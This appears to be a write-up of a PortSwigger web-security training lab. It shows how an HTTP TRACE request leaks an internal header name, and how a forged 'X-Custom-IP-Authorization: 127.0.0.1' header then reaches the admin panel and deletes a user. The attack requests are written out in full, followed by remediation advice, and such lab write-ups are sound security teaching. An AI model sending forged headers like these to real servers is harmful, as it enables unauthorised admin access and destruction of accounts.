# Lab: Authentication Bypass via Information Disclosure

**Category:** Information Disclosure
**Difficulty:** Practitioner
**Lab link:** [Authentication bypass via information disclosure](https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-authentication-bypass)

## Overview

The server uses a custom HTTP header to grant access to the admin panel from localhost. The `TRACE` method echoes the full request back including headers the server adds internally, revealing the header name. Adding that header with value `127.0.0.1` bypasses the authentication check.

## Key Concepts

- **TRACE method:** HTTP TRACE returns the exact request the server received, including any headers added by proxies or the server itself. It is meant for diagnostic use but leaks internal header names when left enabled.
- **Custom IP header for access control:** Some apps grant elevated privileges to requests appearing to come from localhost by checking a header like `X-Custom-IP-Authorization`. This is bypassable because clients can forge the header.

## Attack Flow

### Step 1 — Discover the internal header with TRACE

Send a TRACE request to the root path:

```
TRACE / HTTP/2
Host: LAB-ID.web-security-academy.net
```

The response body echoes the request and reveals a header the server adds:

```
X-Custom-IP-Authorization: YOUR-IP
```

### Step 2 — Access /admin with the spoofed header

Add the header with `127.0.0.1` to impersonate localhost:

```
GET /admin HTTP/2
X-Custom-IP-Authorization: 127.0.0.1
```

The admin panel loads.

### Step 3 — Delete carlos

```
GET /admin/delete?username=carlos HTTP/2
X-Custom-IP-Authorization: 127.0.0.1
```

## Remediation

- Disable the `TRACE` HTTP method on all production servers.
- Never use a client-supplied header as the sole basis for an access control decision — headers can be forged.
- Restrict admin functionality by server-side session role, not by IP address.
